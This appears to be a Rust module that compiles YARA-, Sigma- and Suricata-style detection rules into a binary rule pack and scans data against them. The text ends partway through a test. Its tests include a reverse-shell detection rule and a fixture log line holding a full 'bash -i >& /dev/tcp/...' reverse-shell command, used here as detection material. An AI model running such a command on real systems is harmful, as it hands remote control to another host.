//! Compiler and evaluator for external YARA-style (`.yar`) and Sigma-style (`.yml`) rule packs,
//! serialized into the compact binary `SHRL` format for signing inside `.shld v3` bundles.

use std::fmt;

pub const SHRL_MAGIC: [u8; 4] = *b"SHRL";

/// Errors produced while parsing external `.yar`/`.yml` rules or loading `SHRL` packs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RulePackError {
    InvalidMagic,
    TruncatedData,
    UnsupportedVersion(u16),
    ParseError(String),
}

impl fmt::Display for RulePackError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            RulePackError::InvalidMagic => write!(f, "invalid SHRL rule pack magic"),
            RulePackError::TruncatedData => write!(f, "truncated SHRL rule pack data"),
            RulePackError::UnsupportedVersion(v) => write!(f, "unsupported SHRL version: {v}"),
            RulePackError::ParseError(msg) => write!(f, "rule parse error: {msg}"),
        }
    }
}

impl std::error::Error for RulePackError {}

/// Source syntax family of a compiled external rule.
#[repr(u8)]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CompiledRuleKind {
    YaraBytes = 0,
    SigmaText = 1,
    SuricataPayload = 2,
}

/// Match condition for a compiled rule's pattern list.
#[repr(u8)]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MatchCondition {
    Any = 0,
    All = 1,
}

/// Pattern representation compiled from YARA, Sigma, or Suricata rules.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CompiledPattern {
    /// Exact byte sequence.
    Literal(Vec<u8>),
    /// ASCII case-insensitive byte sequence.
    LiteralNocase(Vec<u8>),
    /// Byte sequence with `None` representing `??` wildcard bytes.
    WildcardHex(Vec<Option<u8>>),
    /// Bounded zero-dependency regular expression (`^`, `$`, `.`, `*`, `+`, `?`, `[]`, `\d`, `\w`, `\s`, `|`).
    Regex { pattern: String, nocase: bool },
}

/// Single compiled external rule stored inside a [`RulePack`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CompiledRule {
    pub id: String,
    pub kind: CompiledRuleKind,
    pub condition: MatchCondition,
    pub mitre: String,
    pub severity: u8,
    pub patterns: Vec<CompiledPattern>,
}

/// Hit returned when scanning a binary buffer or log record against a [`RulePack`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExternalRuleHit {
    pub rule_id: String,
    pub mitre: String,
    pub severity: u8,
    pub first_offset: usize,
}

/// Compiled collection of external YARA-style and Sigma-style detection rules.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RulePack {
    pub rules: Vec<CompiledRule>,
}

impl RulePack {
    /// Compiles a subset of YARA rules (`rule NAME { meta: ... strings: $a = "lit" | { AA BB } condition: any|all of them }`).
    ///
    /// # Errors
    /// Returns [`RulePackError::ParseError`] on malformed hex byte sequences or unclosed rule blocks.
    pub fn compile_yara(source: &str) -> Result<Self, RulePackError> {
        let mut rules = Vec::new();
        let mut lines = source.lines().peekable();
        while let Some(raw_line) = lines.next() {
            let line = raw_line.trim();
            if line.is_empty() || line.starts_with("//") || line.starts_with("/*") {
                continue;
            }
            if let Some(rest) = line.strip_prefix("rule ") {
                let id = rest
                    .split(['{', ' ', '\t', ':'])
                    .next()
                    .unwrap_or("")
                    .trim()
                    .to_string();
                if id.is_empty() {
                    return Err(RulePackError::ParseError(
                        "empty YARA rule name".to_string(),
                    ));
                }
                let mut mitre = String::new();
                let mut severity = 2u8;
                let mut condition = MatchCondition::Any;
                let mut patterns = Vec::new();
                let mut closed = line.contains('}');

                if !closed {
                    for body_raw in lines.by_ref() {
                        let b = body_raw.trim();
                        if b.is_empty() || b.starts_with("//") {
                            continue;
                        }
                        if b.starts_with('}') {
                            closed = true;
                            break;
                        }
                        if b.starts_with("mitre") {
                            if let Some(val) = extract_quoted(b) {
                                mitre = val.to_string();
                            }
                        } else if b.starts_with("severity") {
                            if let Some(val) = extract_quoted(b) {
                                severity = parse_severity_label(val);
                            }
                        } else if b.starts_with('$') {
                            if let Some(rhs) = b.split_once('=').map(|x| x.1.trim()) {
                                patterns.extend(parse_yara_patterns(rhs)?);
                            }
                        } else if b.contains("all of") {
                            condition = MatchCondition::All;
                        } else if b.contains("any of") {
                            condition = MatchCondition::Any;
                        }
                    }
                }
                if !closed {
                    return Err(RulePackError::ParseError(format!(
                        "unclosed YARA rule: {id}"
                    )));
                }
                if !patterns.is_empty() {
                    rules.push(CompiledRule {
                        id,
                        kind: CompiledRuleKind::YaraBytes,
                        condition,
                        mitre,
                        severity,
                        patterns,
                    });
                }
            }
        }
        Ok(Self { rules })
    }

    /// Compiles a subset of Sigma YAML rules (`title:`, `id:`, `level:`, `tags: [attack.tXXXX]`, `contains:` list items).
    ///
    /// # Errors
    /// Returns [`RulePackError::ParseError`] if a rule has no extractable detection terms.
    pub fn compile_sigma(source: &str) -> Result<Self, RulePackError> {
        let mut rules = Vec::new();
        for doc in source.split("\n---") {
            let mut id = String::new();
            let mut title = String::new();
            let mut mitre = String::new();
            let mut severity = 2u8;
            let mut condition = MatchCondition::Any;
            let mut patterns = Vec::new();
            let mut in_detection = false;
            let mut in_tags = false;

            for raw in doc.lines() {
                let line = raw.trim();
                if line.is_empty() || line.starts_with('#') || line == "---" {
                    continue;
                }
                if !raw.starts_with(' ') && !raw.starts_with('\t') {
                    in_detection = line.starts_with("detection:");
                    in_tags = line.starts_with("tags:");
                }
                if let Some(v) = line.strip_prefix("id:") {
                    id = unquote(v.trim());
                } else if let Some(v) = line.strip_prefix("title:") {
                    title = unquote(v.trim());
                } else if let Some(v) = line.strip_prefix("level:") {
                    severity = parse_severity_label(&unquote(v.trim()));
                } else if in_tags {
                    if let Some(item) = line.strip_prefix("- ") {
                        let tag = unquote(item.trim()).to_ascii_lowercase();
                        if let Some(t) = tag.strip_prefix("attack.t") {
                            mitre = format!("T{}", t.to_ascii_uppercase());
                        }
                    }
                } else if in_detection {
                    if let Some(cond) = line.strip_prefix("condition:") {
                        if cond.contains("all") {
                            condition = MatchCondition::All;
                        } else {
                            condition = MatchCondition::Any;
                        }
                    } else if let Some(item) = line.strip_prefix("- ") {
                        let term = unquote(item.trim());
                        if !term.is_empty() {
                            if let Some(re) = term.strip_prefix("re:") {
                                patterns.push(CompiledPattern::Regex {
                                    pattern: re.to_string(),
                                    nocase: true,
                                });
                            } else {
                                patterns.push(CompiledPattern::LiteralNocase(
                                    term.to_ascii_lowercase().into_bytes(),
                                ));
                            }
                        }
                    } else if let Some((k, v)) = line.split_once(':') {
                        let val = unquote(v.trim());
                        if !val.is_empty()
                            && !k.starts_with("selection")
                            && !k.starts_with("filter")
                        {
                            if k.ends_with("|re") {
                                patterns.push(CompiledPattern::Regex {
                                    pattern: val,
                                    nocase: true,
                                });
                            } else if k.ends_with("|startswith") {
                                patterns.push(CompiledPattern::Regex {
                                    pattern: format!("^{}", escape_regex_literal(&val)),
                                    nocase: true,
                                });
                            } else if k.ends_with("|endswith") {
                                patterns.push(CompiledPattern::Regex {
                                    pattern: format!("{}$", escape_regex_literal(&val)),
                                    nocase: true,
                                });
                            } else if k.ends_with("|contains") {
                                patterns.push(CompiledPattern::LiteralNocase(
                                    val.to_ascii_lowercase().into_bytes(),
                                ));
                            }
                        }
                    }
                }
            }
            if !patterns.is_empty() {
                let final_id = if !id.is_empty() {
                    id
                } else if !title.is_empty() {
                    title.replace(' ', "_")
                } else {
                    return Err(RulePackError::ParseError(
                        "Sigma rule missing id/title".to_string(),
                    ));
                };
                rules.push(CompiledRule {
                    id: final_id,
                    kind: CompiledRuleKind::SigmaText,
                    condition,
                    mitre,
                    severity,
                    patterns,
                });
            }
        }
        Ok(Self { rules })
    }

    /// Compiles Suricata `alert ... (msg:"..."; content:"..."; sid:...; classtype:...;)` rules.
    ///
    /// Supports inline `|AA BB|` hex byte escapes inside `content:"..."`.
    ///
    /// # Errors
    /// Returns [`RulePackError::ParseError`] if a `content:"..."` hex escape is malformed.
    pub fn compile_suricata(source: &str) -> Result<Self, RulePackError> {
        let mut rules = Vec::new();
        for raw_line in source.lines() {
            let line = raw_line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            if !line.starts_with("alert ") && !line.starts_with("drop ") {
                continue;
            }
            let Some(lparen) = line.find('(') else {
                continue;
            };
            let Some(rparen) = line.rfind(')') else {
                return Err(RulePackError::ParseError(
                    "unclosed Suricata rule options".to_string(),
                ));
            };
            let opts = &line[lparen + 1..rparen];
            let mut msg = String::new();
            let mut sid = String::new();
            let mut mitre = String::from("T1071");
            let mut severity = 3u8;
            let mut patterns = Vec::new();

            for part in opts.split(';') {
                let p = part.trim();
                if let Some(val) = p.strip_prefix("msg:") {
                    if let Some(q) = extract_quoted(val) {
                        msg = q.to_string();
                    }
                } else if let Some(val) = p.strip_prefix("sid:") {
                    sid = val.trim().to_string();
                } else if let Some(val) = p.strip_prefix("classtype:") {
                    let ct = val.trim();
                    if ct.contains("trojan") || ct.contains("command-and-control") {
                        severity = 4;
                    }
                    mitre = format!("SURICATA:{ct}");
                } else if let Some(val) = p.strip_prefix("content:") {
                    if let Some(q) = extract_quoted(val) {
                        patterns.push(CompiledPattern::Literal(parse_suricata_content(q)?));
                    }
                } else if p == "nocase" {
                    if let Some(CompiledPattern::Literal(bytes)) = patterns.last().cloned() {
                        if let Some(last) = patterns.last_mut() {
                            *last = CompiledPattern::LiteralNocase(bytes);
                        }
                    }
                } else if let Some(val) = p.strip_prefix("pcre:") {
                    if let Some(q) = extract_quoted(val) {
                        let (pat, nocase) = parse_slash_regex(q);
                        patterns.push(CompiledPattern::Regex {
                            pattern: pat,
                            nocase,
                        });
                    }
                }
            }
            if !patterns.is_empty() {
                let id = if sid.is_empty() {
                    if msg.is_empty() {
                        "SURICATA-RULE".to_string()
                    } else {
                        msg
                    }
                } else if msg.is_empty() {
                    format!("SID-{sid}")
                } else {
                    format!("SID-{sid}:{msg}")
                };
                rules.push(CompiledRule {
                    id,
                    kind: CompiledRuleKind::SuricataPayload,
                    condition: MatchCondition::All,
                    mitre,
                    severity,
                    patterns,
                });
            }
        }
        Ok(Self { rules })
    }

    /// Merges another compiled [`RulePack`] into `self`.
    pub fn extend(&mut self, other: Self) {
        self.rules.extend(other.rules);
    }

    /// Serializes the compiled rules into compact binary `SHRL` v2 format.
    #[must_use]
    pub fn to_bytes(&self) -> Vec<u8> {
        let mut out = Vec::new();
        out.extend_from_slice(&SHRL_MAGIC);
        out.extend_from_slice(&2u16.to_le_bytes());
        out.extend_from_slice(&(self.rules.len() as u32).to_le_bytes());
        for r in &self.rules {
            out.push(r.kind as u8);
            out.push(r.condition as u8);
            out.push(r.severity);
            write_str(&mut out, &r.id);
            write_str(&mut out, &r.mitre);
            out.extend_from_slice(&(r.patterns.len() as u16).to_le_bytes());
            for p in &r.patterns {
                match p {
                    CompiledPattern::Literal(bytes) => {
                        out.push(0);
                        out.extend_from_slice(&(bytes.len() as u32).to_le_bytes());
                        out.extend_from_slice(bytes);
                    }
                    CompiledPattern::LiteralNocase(bytes) => {
                        out.push(1);
                        out.extend_from_slice(&(bytes.len() as u32).to_le_bytes());
                        out.extend_from_slice(bytes);
                    }
                    CompiledPattern::WildcardHex(opt_bytes) => {
                        out.push(2);
                        out.extend_from_slice(&(opt_bytes.len() as u32).to_le_bytes());
                        for &ob in opt_bytes {
                            match ob {
                                Some(b) => {
                                    out.push(1);
                                    out.push(b);
                                }
                                None => out.push(0),
                            }
                        }
                    }
                    CompiledPattern::Regex { pattern, nocase } => {
                        out.push(3);
                        out.push(u8::from(*nocase));
                        write_str(&mut out, pattern);
                    }
                }
            }
        }
        out
    }

    /// Deserializes a `SHRL` v1 or v2 binary rule pack.
    ///
    /// # Errors
    /// Returns [`RulePackError`] on invalid magic, version, or truncated payload.
    pub fn from_bytes(raw: &[u8]) -> Result<Self, RulePackError> {
        if raw.len() < 10 {
            return Err(RulePackError::TruncatedData);
        }
        if raw[0..4] != SHRL_MAGIC {
            return Err(RulePackError::InvalidMagic);
        }
        let ver = u16::from_le_bytes([raw[4], raw[5]]);
        if ver != 1 && ver != 2 {
            return Err(RulePackError::UnsupportedVersion(ver));
        }
        let count = u32::from_le_bytes([raw[6], raw[7], raw[8], raw[9]]) as usize;
        let mut pos = 10usize;
        let mut rules = Vec::with_capacity(count.min(4096));
        for _ in 0..count {
            if pos + 3 > raw.len() {
                return Err(RulePackError::TruncatedData);
            }
            let kind = match raw[pos] {
                0 => CompiledRuleKind::YaraBytes,
                1 => CompiledRuleKind::SigmaText,
                2 => CompiledRuleKind::SuricataPayload,
                other => {
                    return Err(RulePackError::ParseError(format!(
                        "unknown rule kind tag: {other}"
                    )));
                }
            };
            let condition = if raw[pos + 1] == 0 {
                MatchCondition::Any
            } else {
                MatchCondition::All
            };
            let severity = raw[pos + 2];
            pos += 3;
            let id = read_str(raw, &mut pos)?;
            let mitre = read_str(raw, &mut pos)?;
            if pos + 2 > raw.len() {
                return Err(RulePackError::TruncatedData);
            }
            let n_pat = u16::from_le_bytes([raw[pos], raw[pos + 1]]) as usize;
            pos += 2;
            let mut patterns = Vec::with_capacity(n_pat.min(64));
            for _ in 0..n_pat {
                if ver == 1 {
                    if pos + 4 > raw.len() {
                        return Err(RulePackError::TruncatedData);
                    }
                    let p_len =
                        u32::from_le_bytes([raw[pos], raw[pos + 1], raw[pos + 2], raw[pos + 3]])
                            as usize;
                    pos += 4;
                    if pos + p_len > raw.len() {
                        return Err(RulePackError::TruncatedData);
                    }
                    patterns.push(CompiledPattern::Literal(raw[pos..pos + p_len].to_vec()));
                    pos += p_len;
                } else {
                    if pos >= raw.len() {
                        return Err(RulePackError::TruncatedData);
                    }
                    let ptag = raw[pos];
                    pos += 1;
                    match ptag {
                        0 | 1 => {
                            if pos + 4 > raw.len() {
                                return Err(RulePackError::TruncatedData);
                            }
                            let p_len = u32::from_le_bytes([
                                raw[pos],
                                raw[pos + 1],
                                raw[pos + 2],
                                raw[pos + 3],
                            ]) as usize;
                            pos += 4;
                            if pos + p_len > raw.len() {
                                return Err(RulePackError::TruncatedData);
                            }
                            let bytes = raw[pos..pos + p_len].to_vec();
                            pos += p_len;
                            if ptag == 0 {
                                patterns.push(CompiledPattern::Literal(bytes));
                            } else {
                                patterns.push(CompiledPattern::LiteralNocase(bytes));
                            }
                        }
                        2 => {
                            if pos + 4 > raw.len() {
                                return Err(RulePackError::TruncatedData);
                            }
                            let w_len = u32::from_le_bytes([
                                raw[pos],
                                raw[pos + 1],
                                raw[pos + 2],
                                raw[pos + 3],
                            ]) as usize;
                            pos += 4;
                            let mut wpat = Vec::with_capacity(w_len.min(4096));
                            for _ in 0..w_len {
                                if pos >= raw.len() {
                                    return Err(RulePackError::TruncatedData);
                                }
                                let present = raw[pos];
                                pos += 1;
                                if present == 0 {
                                    wpat.push(None);
                                } else {
                                    if pos >= raw.len() {
                                        return Err(RulePackError::TruncatedData);
                                    }
                                    wpat.push(Some(raw[pos]));
                                    pos += 1;
                                }
                            }
                            patterns.push(CompiledPattern::WildcardHex(wpat));
                        }
                        3 => {
                            if pos >= raw.len() {
                                return Err(RulePackError::TruncatedData);
                            }
                            let nocase = raw[pos] != 0;
                            pos += 1;
                            let pattern = read_str(raw, &mut pos)?;
                            patterns.push(CompiledPattern::Regex { pattern, nocase });
                        }
                        other => {
                            return Err(RulePackError::ParseError(format!(
                                "unknown pattern tag: {other}"
                            )));
                        }
                    }
                }
            }
            rules.push(CompiledRule {
                id,
                kind,
                condition,
                mitre,
                severity,
                patterns,
            });
        }
        Ok(Self { rules })
    }

    /// Scans raw binary bytes against all compiled `YaraBytes` rules.
    pub fn scan_bytes(&self, data: &[u8], out: &mut Vec<ExternalRuleHit>) {
        for r in &self.rules {
            if r.kind != CompiledRuleKind::YaraBytes {
                continue;
            }
            if let Some(off) = evaluate_patterns(data, &r.patterns, r.condition) {
                out.push(ExternalRuleHit {
                    rule_id: r.id.clone(),
                    mitre: r.mitre.clone(),
                    severity: r.severity,
                    first_offset: off,
                });
            }
        }
    }

    /// Scans a log line (case-insensitive) against all compiled `SigmaText` rules.
    pub fn scan_log_line(&self, line: &str, out: &mut Vec<ExternalRuleHit>) {
        let lower = line.to_ascii_lowercase();
        let bytes = lower.as_bytes();
        for r in &self.rules {
            if r.kind != CompiledRuleKind::SigmaText {
                continue;
            }
            if let Some(off) = evaluate_patterns(bytes, &r.patterns, r.condition) {
                out.push(ExternalRuleHit {
                    rule_id: r.id.clone(),
                    mitre: r.mitre.clone(),
                    severity: r.severity,
                    first_offset: off,
                });
            }
        }
    }

    /// Scans raw network/stream payload bytes against all compiled `SuricataPayload` rules.
    pub fn scan_payload(&self, data: &[u8], out: &mut Vec<ExternalRuleHit>) {
        for r in &self.rules {
            if r.kind != CompiledRuleKind::SuricataPayload {
                continue;
            }
            if let Some(off) = evaluate_patterns(data, &r.patterns, r.condition) {
                out.push(ExternalRuleHit {
                    rule_id: r.id.clone(),
                    mitre: r.mitre.clone(),
                    severity: r.severity,
                    first_offset: off,
                });
            }
        }
    }
}

fn evaluate_patterns(
    haystack: &[u8],
    patterns: &[CompiledPattern],
    cond: MatchCondition,
) -> Option<usize> {
    if patterns.is_empty() {
        return None;
    }
    let mut first_hit: Option<usize> = None;
    for pat in patterns {
        let found = match pat {
            CompiledPattern::Literal(p) => {
                if p.is_empty() || haystack.len() < p.len() {
                    None
                } else {
                    haystack.windows(p.len()).position(|w| w == p.as_slice())
                }
            }
            CompiledPattern::LiteralNocase(p) => {
                if p.is_empty() || haystack.len() < p.len() {
                    None
                } else {
                    haystack
                        .windows(p.len())
                        .position(|w| w.eq_ignore_ascii_case(p))
                }
            }
            CompiledPattern::WildcardHex(wp) => {
                if wp.is_empty() || haystack.len() < wp.len() {
                    None
                } else {
                    haystack.windows(wp.len()).position(|w| {
                        w.iter()
                            .zip(wp.iter())
                            .all(|(&b, &ob)| ob.is_none_or(|x| b == x))
                    })
                }
            }
            CompiledPattern::Regex { pattern, nocase } => regex_find(haystack, pattern, *nocase),
        };
        match (cond, found) {
            (MatchCondition::Any, Some(pos)) => return Some(pos),
            (MatchCondition::All, Some(pos)) => {
                if first_hit.is_none() {
                    first_hit = Some(pos);
                }
            }
            (MatchCondition::All, None) => return None,
            (MatchCondition::Any, None) => {}
        }
    }
    first_hit
}

fn parse_yara_patterns(rhs: &str) -> Result<Vec<CompiledPattern>, RulePackError> {
    let mut out = Vec::new();
    if let Some(q) = extract_quoted(rhs) {
        let after_quote = rhs.rsplit('"').next().unwrap_or("");
        let nocase = after_quote.contains("nocase");
        let wide = after_quote.contains("wide");
        let ascii = after_quote.contains("ascii") || !wide;
        if ascii {
            if nocase {
                out.push(CompiledPattern::LiteralNocase(
                    q.to_ascii_lowercase().into_bytes(),
                ));
            } else {
                out.push(CompiledPattern::Literal(q.as_bytes().to_vec()));
            }
        }
        if wide {
            let mut utf16 = Vec::with_capacity(q.len() * 2);
            for b in q.as_bytes() {
                utf16.push(*b);
                utf16.push(0);
            }
            out.push(if nocase {
                CompiledPattern::LiteralNocase(utf16)
            } else {
                CompiledPattern::Literal(utf16)
            });
        }
        return Ok(out);
    }
    if rhs.starts_with('/') {
        let (pat, nocase) = parse_slash_regex(rhs);
        if !pat.is_empty() {
            out.push(CompiledPattern::Regex {
                pattern: pat,
                nocase,
            });
        }
        return Ok(out);
    }
    if let Some(inner) = rhs.strip_prefix('{').and_then(|s| s.strip_suffix('}')) {
        let mut bytes = Vec::new();
        for tok in inner.split_whitespace() {
            if tok == "??" {
                bytes.push(None);
                continue;
            }
            if tok.len() != 2 {
                return Err(RulePackError::ParseError(format!(
                    "invalid hex token: {tok}"
                )));
            }
            let b = u8::from_str_radix(tok, 16)
                .map_err(|_| RulePackError::ParseError(format!("non-hex byte: {tok}")))?;
            bytes.push(Some(b));
        }
        if !bytes.is_empty() {
            out.push(CompiledPattern::WildcardHex(bytes));
        }
        return Ok(out);
    }
    Ok(out)
}

fn parse_slash_regex(raw: &str) -> (String, bool) {
    let trimmed = raw.trim();
    if let Some(rest) = trimmed.strip_prefix('/') {
        if let Some(end) = rest.rfind('/') {
            let body = &rest[..end];
            let flags = &rest[end + 1..];
            return (body.to_string(), flags.contains('i'));
        }
    }
    (trimmed.to_string(), false)
}

fn escape_regex_literal(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        if matches!(
            ch,
            '.' | '*' | '+' | '?' | '[' | ']' | '(' | ')' | '{' | '}' | '^' | '$' | '|' | '\\'
        ) {
            out.push('\\');
        }
        out.push(ch);
    }
    out
}

/// Zero-dependency bounded regex search on byte slices.
/// Supports `^`, `$`, `.`, `*`, `+`, `?`, `\d`, `\w`, `\s`, `[a-z0-9]`, `|` top-level alternation.
fn regex_find(haystack: &[u8], pattern: &str, nocase: bool) -> Option<usize> {
    for branch in pattern.split('|') {
        if let Some(off) = regex_find_branch(haystack, branch, nocase) {
            return Some(off);
        }
    }
    None
}

fn regex_find_branch(haystack: &[u8], branch: &str, nocase: bool) -> Option<usize> {
    let (anchored_start, pat) = if let Some(rest) = branch.strip_prefix('^') {
        (true, rest)
    } else {
        (false, branch)
    };
    let (anchored_end, pat) = if let Some(rest) = pat.strip_suffix('$') {
        (true, rest)
    } else {
        (false, pat)
    };
    let tokens = tokenize_regex(pat);
    if anchored_start {
        if regex_match_here(haystack, 0, &tokens, 0, nocase, anchored_end, 0) {
            return Some(0);
        }
        return None;
    }
    (0..=haystack.len())
        .find(|&start| regex_match_here(haystack, start, &tokens, 0, nocase, anchored_end, 0))
}

#[derive(Clone)]
enum ReAtom {
    Any,
    Lit(u8),
    Digit,
    Word,
    Space,
    Class {
        negated: bool,
        ranges: Vec<(u8, u8)>,
    },
}

#[derive(Clone)]
struct ReToken {
    atom: ReAtom,
    min: usize,
    max: usize, // usize::MAX = unbounded
}

fn tokenize_regex(pat: &str) -> Vec<ReToken> {
    let bytes = pat.as_bytes();
    let mut i = 0usize;
    let mut out = Vec::new();
    while i < bytes.len() {
        let atom = match bytes[i] {
            b'\\' if i + 1 < bytes.len() => {
                i += 1;
                match bytes[i] {
                    b'd' => ReAtom::Digit,
                    b'w' => ReAtom::Word,
                    b's' => ReAtom::Space,
                    c => ReAtom::Lit(c),
                }
            }
            b'.' => ReAtom::Any,
            b'[' => {
                i += 1;
                let negated = i < bytes.len() && bytes[i] == b'^';
                if negated {
                    i += 1;
                }
                let mut ranges = Vec::new();
                while i < bytes.len() && bytes[i] != b']' {
                    if i + 2 < bytes.len() && bytes[i + 1] == b'-' && bytes[i + 2] != b']' {
                        ranges.push((bytes[i], bytes[i + 2]));
                        i += 3;
                    } else {
                        ranges.push((bytes[i], bytes[i]));
                        i += 1;
                    }
                }
                ReAtom::Class { negated, ranges }
            }
            c => ReAtom::Lit(c),
        };
        i += 1;
        let (min, max) = if i < bytes.len() {
            match bytes[i] {
                b'*' => {
                    i += 1;
                    (0, usize::MAX)
                }
                b'+' => {
                    i += 1;
                    (1, usize::MAX)
                }
                b'?' => {
                    i += 1;
                    (0, 1)
                }
                _ => (1, 1),
            }
        } else {
            (1, 1)
        };
        out.push(ReToken { atom, min, max });
    }
    out
}

fn atom_matches(atom: &ReAtom, b: u8, nocase: bool) -> bool {
    match atom {
        ReAtom::Any => b != b'\n',
        ReAtom::Lit(c) => {
            if nocase {
                b.eq_ignore_ascii_case(c)
            } else {
                b == *c
            }
        }
        ReAtom::Digit => b.is_ascii_digit(),
        ReAtom::Word => b.is_ascii_alphanumeric() || b == b'_',
        ReAtom::Space => b.is_ascii_whitespace(),
        ReAtom::Class { negated, ranges } => {
            let bl = if nocase { b.to_ascii_lowercase() } else { b };
            let hit = ranges.iter().any(|&(lo, hi)| {
                let (l, h) = if nocase {
                    (lo.to_ascii_lowercase(), hi.to_ascii_lowercase())
                } else {
                    (lo, hi)
                };
                bl >= l && bl <= h
            });
            if *negated {
                !hit
            } else {
                hit
            }
        }
    }
}

fn regex_match_here(
    haystack: &[u8],
    hpos: usize,
    tokens: &[ReToken],
    tpos: usize,
    nocase: bool,
    anchored_end: bool,
    depth: usize,
) -> bool {
    if depth > 512 {
        return false;
    }
    if tpos == tokens.len() {
        return !anchored_end || hpos == haystack.len();
    }
    let tok = &tokens[tpos];
    let mut max_match = 0usize;
    while hpos + max_match < haystack.len()
        && max_match < tok.max
        && atom_matches(&tok.atom, haystack[hpos + max_match], nocase)
    {
        max_match += 1;
    }
    if max_match < tok.min {
        return false;
    }
    for k in (tok.min..=max_match).rev() {
        if regex_match_here(
            haystack,
            hpos + k,
            tokens,
            tpos + 1,
            nocase,
            anchored_end,
            depth + 1,
        ) {
            return true;
        }
    }
    false
}

fn parse_suricata_content(raw: &str) -> Result<Vec<u8>, RulePackError> {
    let mut out = Vec::new();
    let bytes = raw.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'|' {
            let Some(rel_end) = bytes[i + 1..].iter().position(|&b| b == b'|') else {
                return Err(RulePackError::ParseError(
                    "unclosed |hex| in Suricata content".to_string(),
                ));
            };
            let hex_part = std::str::from_utf8(&bytes[i + 1..i + 1 + rel_end])
                .map_err(|_| RulePackError::ParseError("non-utf8 hex escape".to_string()))?;
            for tok in hex_part.split_whitespace() {
                if tok.len() != 2 {
                    return Err(RulePackError::ParseError(format!(
                        "invalid Suricata hex token: {tok}"
                    )));
                }
                let b = u8::from_str_radix(tok, 16).map_err(|_| {
                    RulePackError::ParseError(format!("non-hex Suricata byte: {tok}"))
                })?;
                out.push(b);
            }
            i += rel_end + 2;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    Ok(out)
}

fn extract_quoted(s: &str) -> Option<&str> {
    let start = s.find('"')?;
    let rest = &s[start + 1..];
    let end = rest.find('"')?;
    Some(&rest[..end])
}

fn unquote(s: &str) -> String {
    s.trim_matches(|c| c == '"' || c == '\'').to_string()
}

fn parse_severity_label(label: &str) -> u8 {
    match label.to_ascii_lowercase().as_str() {
        "low" | "info" => 1,
        "medium" => 2,
        "high" => 3,
        "critical" => 4,
        _ => 2,
    }
}

fn write_str(out: &mut Vec<u8>, s: &str) {
    out.extend_from_slice(&(s.len() as u16).to_le_bytes());
    out.extend_from_slice(s.as_bytes());
}

fn read_str(raw: &[u8], pos: &mut usize) -> Result<String, RulePackError> {
    if *pos + 2 > raw.len() {
        return Err(RulePackError::TruncatedData);
    }
    let len = u16::from_le_bytes([raw[*pos], raw[*pos + 1]]) as usize;
    *pos += 2;
    if *pos + len > raw.len() {
        return Err(RulePackError::TruncatedData);
    }
    let s = String::from_utf8_lossy(&raw[*pos..*pos + len]).into_owned();
    *pos += len;
    Ok(s)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_compile_yara_and_sigma_roundtrip() {
        let yar = r#"
rule Test_Packer_Stub {
    meta:
        mitre = "T1027.002"
        severity = "high"
    strings:
        $h1 = { 7F 45 4C 46 DE AD BE EF }
        $s1 = "UPX!"
    condition:
        any of them
}
"#;
        let sigma = r#"
title: Suspicious Reverse Shell
id: SIG-001
level: critical
tags:
    - attack.t1059.004
detection:
    selection:
        - "/dev/tcp/"
        - "bash -i"
    condition: all of selection
"#;
        let mut pack = RulePack::compile_yara(yar).unwrap();
        pack.extend(RulePack::compile_sigma(sigma).unwrap());
        assert_eq!(pack.rules.len(), 2);

        let raw = pack.to_bytes();
        let reloaded = RulePack::from_bytes(&raw).unwrap();
        assert_eq!(reloaded, pack);

        let mut bhits = Vec::new();
        reloaded.scan_bytes(b"\x00\x00\x7fELF\xde\xad\xbe\xef\x00", &mut bhits);
        assert_eq!(bhits.len(), 1);
        assert_eq!(bhits[0].rule_id, "Test_Packer_Stub");
        assert_eq!(bhits[0].first_offset, 2);

        let mut lhits = Vec::new();
        reloaded.scan_log_line("exec: bash -i >& /dev/tcp/10.0.0.1/4444", &mut lhits);
        assert_eq!(lhits.len(), 1);
        assert_eq!(lhits[0].mitre, "T1059.004");
        assert_eq!(lhits[0].severity, 4);

        let suricata = r#"
alert tcp any any -> any any (msg:"ET MALWARE Beacon Magic"; content:"|DE AD BE EF|"; content:"cmd="; classtype:trojan-activity; sid:2099001;)
"#;
        let spack = RulePack::compile_suricata(suricata).unwrap();
        let sraw = spack.to_bytes();
        let sreloaded = RulePack::from_bytes(&sraw).unwrap();
        let mut phits = Vec::new();
        sreloaded.scan_payload(b"hdr\xde\xad\xbe\xefpayloadcmd=whoami", &mut phits);
        assert_eq!(phits.len(), 1);
        assert!(phits[0].rule_id.contains("2099001"));
        assert_eq!(phits[0].severity, 4);
    }

    #[test]
    fn test_rule_compiler_error_paths_and_all_condition_rejection() {
        // Malformed YARA hex
        assert!(RulePack::compile_yara(
            "rule Bad {\nstrings:\n  $a = { ZZ }\ncondition:\n  any of them\n}"
        )
        .is_err());
        // Unclosed Suricata |hex|
        assert!(RulePack::compile_suricata(
            r#"alert tcp any any -> any any (msg:"bad"; content:"|DE AD"; sid:1;)"#
        )
        .is_err());
        // Invalid SHRL magic/version/truncation
        assert_eq!(
            RulePack::from_bytes(b"NOPE000000"),
            Err(RulePackError::InvalidMagic)
        );
        assert_eq!(
            RulePack::from_bytes(b"SHRL"),
            Err(RulePackError::TruncatedData)
        );

        // MatchCondition::All must NOT trigger if only 1 of 2 patterns matches
        let sigma = "title: TwoPat\nid: S2\nlevel: medium\ndetection:\n  selection:\n    - \"alpha\"\n    - \"beta\"\n  condition: all of selection\n";
        let pack = RulePack::compile_sigma(sigma).unwrap();
        let mut hits = Vec::new();
        pack.scan_log_line("only alpha present", &mut hits);
        assert!(hits.is_empty());
        pack.scan_log_line("ALPHA and BETA present", &mut hits);
        assert_eq!(hits.len(), 1);
    }

    #[test]
    fn test_yara_wide_wildcard_suricata_pcre_and_sigma_regex() {
        let yar = r#"
rule Yara_Wide_And_Wildcard {
